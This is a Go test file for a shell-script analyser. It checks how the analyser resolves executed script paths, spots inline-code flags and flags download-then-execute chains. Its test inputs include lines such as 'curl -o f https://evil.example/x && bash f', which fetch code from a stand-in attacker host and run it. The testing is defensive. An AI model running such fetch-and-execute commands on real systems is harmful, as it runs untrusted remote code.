package analysis

import (
	"strings"
	"testing"

	"github.com/v0lka/flowsh/engine"
	"github.com/v0lka/flowsh/front/bash"
)

func TestCleanScriptPath(t *testing.T) {
	cases := []struct{ in, want string }{
		{"f", "f"},
		{"./f", "f"},
		{"././/f", "f"},
		{"/tmp/f", "/tmp/f"},
		{"bin/../f", "f"},
		{"sub/./f", "sub/f"},
		{"..", ".."},
		{"", ""},
		{".", ""},
		{"./", ""},
	}
	for _, tc := range cases {
		if got := cleanScriptPath(tc.in); got != tc.want {
			t.Errorf("cleanScriptPath(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}
}

func TestIsCodeStringFlag(t *testing.T) {
	cases := []struct {
		base, flag string
		want       bool
	}{
		{"bash", "-c", true},
		{"bash", "-ec", true}, // clustered short flags
		{"sh", "--command", true},
		{"bash", "-e", false}, // errexit leaves the operand a script
		{"bash", "--noprofile", false},
		{"python3", "-c", true},
		{"python3", "-u", false},
		{"perl", "-e", true},
		{"perl", "-E", true},
		{"ruby", "-e", true},
		{"node", "-e", true},
		{"node", "-p", true},
		{"node", "--eval=x", true},
		{"php", "-r", true},
		{"source", "-c", false}, // reads a file operand
		{".", "-e", false},
	}
	for _, tc := range cases {
		if got := isCodeStringFlag(tc.base, tc.flag); got != tc.want {
			t.Errorf("isCodeStringFlag(%q, %q) = %v, want %v", tc.base, tc.flag, got, tc.want)
		}
	}
}

func TestExecutedScriptPath(t *testing.T) {
	lit := func(v string) *bash.Word { return &bash.Word{Value: v, Literal: true} }
	dyn := func(v string) *bash.Word { return &bash.Word{Value: v, Literal: false} }
	cases := []struct {
		name string
		cmd  *bash.Command
		want string
	}{
		{"direct relative", &bash.Command{Name: "./f"}, "f"},
		{"direct absolute", &bash.Command{Name: "/tmp/f"}, "/tmp/f"},
		{"bare name is PATH lookup", &bash.Command{Name: "f"}, ""},
		{"shell script operand", &bash.Command{Name: "bash", Args: []*bash.Word{lit("f")}}, "f"},
		{"shell flag then script", &bash.Command{Name: "sh", Args: []*bash.Word{lit("-e"), lit("./f")}}, "f"},
		{"shell code string", &bash.Command{Name: "bash", Args: []*bash.Word{lit("-c"), lit("f")}}, ""},
		{"shell clustered code flag", &bash.Command{Name: "bash", Args: []*bash.Word{lit("-ec"), lit("f")}}, ""},
		{"source operand", &bash.Command{Name: "source", Args: []*bash.Word{lit("f")}}, "f"},
		{"dot operand", &bash.Command{Name: ".", Args: []*bash.Word{lit("f")}}, "f"},
		{"awk operand is program text", &bash.Command{Name: "awk", Args: []*bash.Word{lit("f")}}, ""},
		{"nil command", nil, ""},

		// Issue 18: value-taking options consume their separate value so the
		// option value is never mistaken for the script operand.
		{"bash -o pipefail f", &bash.Command{Name: "bash", Args: []*bash.Word{lit("-o"), lit("pipefail"), lit("f")}}, "f"},
		{"bash -O extglob f", &bash.Command{Name: "bash", Args: []*bash.Word{lit("-O"), lit("extglob"), lit("f")}}, "f"},
		{"bash --rcfile value f", &bash.Command{Name: "bash", Args: []*bash.Word{lit("--rcfile"), lit("/dev/null"), lit("f")}}, "f"},
		{"bash --rcfile=value f", &bash.Command{Name: "bash", Args: []*bash.Word{lit("--rcfile=/dev/null"), lit("f")}}, "f"},
		{"bash --init-file value f", &bash.Command{Name: "bash", Args: []*bash.Word{lit("--init-file"), lit("/dev/null"), lit("f")}}, "f"},
		{"bash --rcfile before -c", &bash.Command{Name: "bash", Args: []*bash.Word{lit("--rcfile"), lit("/dev/null"), lit("-c"), lit("echo hi")}}, ""},
		{"bash known long flag f", &bash.Command{Name: "bash", Args: []*bash.Word{lit("--noprofile"), lit("f")}}, "f"},
		{"bash -s reads stdin not script", &bash.Command{Name: "bash", Args: []*bash.Word{lit("-s"), lit("f")}}, ""},
		{"bash --version exits before script", &bash.Command{Name: "bash", Args: []*bash.Word{lit("--version"), lit("f")}}, ""},
		{"python3 -W ignore f", &bash.Command{Name: "python3", Args: []*bash.Word{lit("-W"), lit("ignore"), lit("f")}}, "f"},
		{"python3 -Wignore f", &bash.Command{Name: "python3", Args: []*bash.Word{lit("-Wignore"), lit("f")}}, "f"},
		{"python3 -X dev f", &bash.Command{Name: "python3", Args: []*bash.Word{lit("-X"), lit("dev"), lit("f")}}, "f"},
		{"python3 -m module has no script", &bash.Command{Name: "python3", Args: []*bash.Word{lit("-m"), lit("pip"), lit("install")}}, ""},
		{"node --require hook.js f", &bash.Command{Name: "node", Args: []*bash.Word{lit("--require"), lit("hook.js"), lit("f")}}, "f"},
		{"node --require=hook.js f", &bash.Command{Name: "node", Args: []*bash.Word{lit("--require=hook.js"), lit("f")}}, "f"},
		{"node --import hook.js f", &bash.Command{Name: "node", Args: []*bash.Word{lit("--import"), lit("hook.js"), lit("f")}}, "f"},
		{"node -r hook.js f", &bash.Command{Name: "node", Args: []*bash.Word{lit("-r"), lit("hook.js"), lit("f")}}, "f"},
		{"node -rhook.js f", &bash.Command{Name: "node", Args: []*bash.Word{lit("-rhook.js"), lit("f")}}, "f"},
		{"option value may be dynamic", &bash.Command{Name: "bash", Args: []*bash.Word{lit("-o"), dyn("$opt"), lit("f")}}, "f"},
		{"missing option value", &bash.Command{Name: "bash", Args: []*bash.Word{lit("-o")}}, ""},

		// Issue 39: stop at the first non-option operand; a dynamic script is
		// unknown, and a later literal word is a positional argument, not the
		// script.
		{"dynamic script before literal arg", &bash.Command{Name: "bash", Args: []*bash.Word{dyn("$x"), lit("f")}}, ""},
		{"dynamic script only", &bash.Command{Name: "bash", Args: []*bash.Word{dyn("$x")}}, ""},
		{"dynamic script after value option", &bash.Command{Name: "bash", Args: []*bash.Word{lit("-o"), lit("pipefail"), dyn("$x"), lit("f")}}, ""},
		{"source dynamic script before literal arg", &bash.Command{Name: "source", Args: []*bash.Word{dyn("$x"), lit("f")}}, ""},
		{"second operand is not the script", &bash.Command{Name: "bash", Args: []*bash.Word{lit("f"), lit("g")}}, "f"},
		{"double dash terminator", &bash.Command{Name: "bash", Args: []*bash.Word{lit("--"), lit("f")}}, "f"},
		{"double dash then dynamic", &bash.Command{Name: "bash", Args: []*bash.Word{lit("--"), dyn("$x")}}, ""},
		{"bare dash is not a file", &bash.Command{Name: "bash", Args: []*bash.Word{lit("-")}}, ""},

		// Unknown options are conservative: the following word could be the
		// option's value, so it is not read as the script.
		{"unknown long option", &bash.Command{Name: "bash", Args: []*bash.Word{lit("--bogus"), lit("f")}}, ""},
		{"unknown short option", &bash.Command{Name: "bash", Args: []*bash.Word{lit("-q"), lit("f")}}, ""},
		{"unknown long option with value is self-contained", &bash.Command{Name: "node", Args: []*bash.Word{lit("--bogus=x"), lit("f")}}, "f"},
	}
	for _, tc := range cases {
		if got := executedScriptPath(tc.cmd); got != tc.want {
			t.Errorf("%s: executedScriptPath = %q, want %q", tc.name, got, tc.want)
		}
	}
}

func TestFailureBranchRanges(t *testing.T) {
	off := func(src, sub string) bash.Pos {
		i := strings.Index(src, sub)
		if i < 0 {
			t.Fatalf("substring %q not in %q", sub, src)
		}
		return bash.Pos{Line: 1, Col: i + 1, Offset: i}
	}
	src := "curl -o f https://evil.example/x || bash f"
	b := failureBranchRanges(bash.Bash, "script", src)
	if !b.known {
		t.Fatal("failureBranchRanges: branch view not known for valid source")
	}
	if !b.insideFailure(off(src, "bash f")) {
		t.Errorf("|| right-hand side not marked as failure branch")
	}
	if b.insideFailure(off(src, "curl")) {
		t.Errorf("|| left-hand side wrongly marked as failure branch")
	}

	src = "curl -o f https://evil.example/x && bash f"
	b = failureBranchRanges(bash.Bash, "script", src)
	if b.insideFailure(off(src, "bash f")) {
		t.Errorf("&& right-hand side wrongly marked as failure branch")
	}

	// A || nested in a command substitution is still walked.
	src = `curl -o f URL && echo "$(true || bash f)"`
	b = failureBranchRanges(bash.Bash, "script", src)
	if !b.insideFailure(off(src, "bash f")) {
		t.Errorf("nested command-substitution || right-hand side not marked")
	}
	if b.insideFailure(off(src, "true ||")) {
		t.Errorf("nested || left-hand side wrongly marked")
	}

	if got := failureBranchRanges(bash.Bash, "script", "if then"); got.known {
		t.Errorf("unparseable source reported a known branch view")
	}
}

func TestApplyDownloadCradlesLinksOrderedChain(t *testing.T) {
	ingest := engine.Effect{
		Kind:    engine.KindFSWrite,
		Target:  engine.ScopeOf("f"),
		Mode:    engine.ModeDirect,
		NetFlow: engine.FlowIngest,
	}
	effects := []engine.Effect{ingest}
	curl := &bash.Command{Name: "curl", Pos: bash.Pos{Line: 1, Col: 1}}
	cmds := []*bash.Command{
		curl,
		{Name: "chmod", Pos: bash.Pos{Line: 1, Col: 20}},
		{Name: "./f", Pos: bash.Pos{Line: 1, Col: 35}},
	}
	ders := []engine.Derivation{{
		Effect: ingest,
		Atoms: []engine.Atom{{
			Kind: engine.AtomCommand,
			Text: "curl",
			Loc:  &engine.SourceLoc{Line: 1, Col: 1},
		}},
	}}
	branches := cradleBranches{known: true}

	out := applyDownloadCradles(effects, cmds, ders, branches)
	var sink *engine.Effect
	for i := range out {
		if out[i].NetFlow == engine.FlowCradle {
			sink = &out[i]
		}
	}
	if sink == nil {
		t.Fatalf("no cradle sink added: %v", out)
	}
	if sink.Kind != engine.KindCodeExec || !sink.Target.Contains("f") {
		t.Errorf("cradle sink = %v, want CodeExec over f", sink)
	}

	// The same commands without an ingest write add nothing.
	if got := applyDownloadCradles([]engine.Effect{}, cmds, ders, branches); len(got) != 0 {
		t.Errorf("no ingest write must add no sink, got %v", got)
	}

	// Executing before the real download command (which produced the ingest) is
	// not a download-then-run, even when a non-fetch `curl` invocation precedes
	// the execution (Issue 26).
	version := &bash.Command{Name: "curl", Pos: bash.Pos{Line: 1, Col: 1}}
	run := &bash.Command{Name: "./f", Pos: bash.Pos{Line: 1, Col: 16}}
	download := &bash.Command{Name: "curl", Pos: bash.Pos{Line: 1, Col: 25}}
	reordered := []*bash.Command{version, run, download}
	reorderedDers := []engine.Derivation{{
		Effect: ingest,
		Atoms: []engine.Atom{{
			Kind: engine.AtomCommand,
			Text: "curl",
			Loc:  &engine.SourceLoc{Line: 1, Col: 25},
		}},
	}}
	if got := applyDownloadCradles(effects, reordered, reorderedDers, branches); len(got) != len(effects) {
		t.Errorf("exec before the ingest-producing fetch must add no sink, got %v", got)
	}

	// A branch view that is not known (parse failed) must not assert an
	// assembled flow.
	if got := applyDownloadCradles(effects, cmds, ders, cradleBranches{}); len(got) != len(effects) {
		t.Errorf("unknown branch view must add no sink, got %v", got)
	}

	// An execution on the right-hand side of || is a failure branch and must not
	// be linked (Issue 38).
	failBranches := cradleBranches{
		known:   true,
		failure: []offsetRange{{start: 30, end: 40}},
	}
	failed := []*bash.Command{
		curl,
		{Name: "./f", Pos: bash.Pos{Line: 1, Col: 31, Offset: 30}},
	}
	if got := applyDownloadCradles(effects, failed, ders, failBranches); len(got) != len(effects) {
		t.Errorf("|| failure-branch execution must add no sink, got %v", got)
	}
}
